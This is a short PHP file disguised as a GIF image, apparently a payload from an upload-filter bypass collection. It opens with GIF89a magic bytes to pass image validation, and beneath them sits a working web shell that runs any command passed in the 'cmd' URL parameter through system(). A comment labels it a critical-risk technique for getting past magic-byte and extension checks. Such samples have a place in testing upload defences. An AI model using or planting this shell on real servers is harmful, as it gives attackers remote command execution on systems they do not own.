GIF89a
<?php
/**
 * GIF-PHP Polyglot File
 * Filename: polyglot.php (or .gif.php)
 * Technique: File appears as valid GIF but contains PHP code
 * Bypass: Magic byte validation + Extension filtering
 * Risk: CRITICAL
 * 
 * This file starts with GIF89a magic bytes to pass image validation
 * but contains executable PHP code.
 */

if(isset($_GET['cmd'])){
    echo "<pre>";
    system($_GET['cmd']);
    echo "</pre>";
}
?>
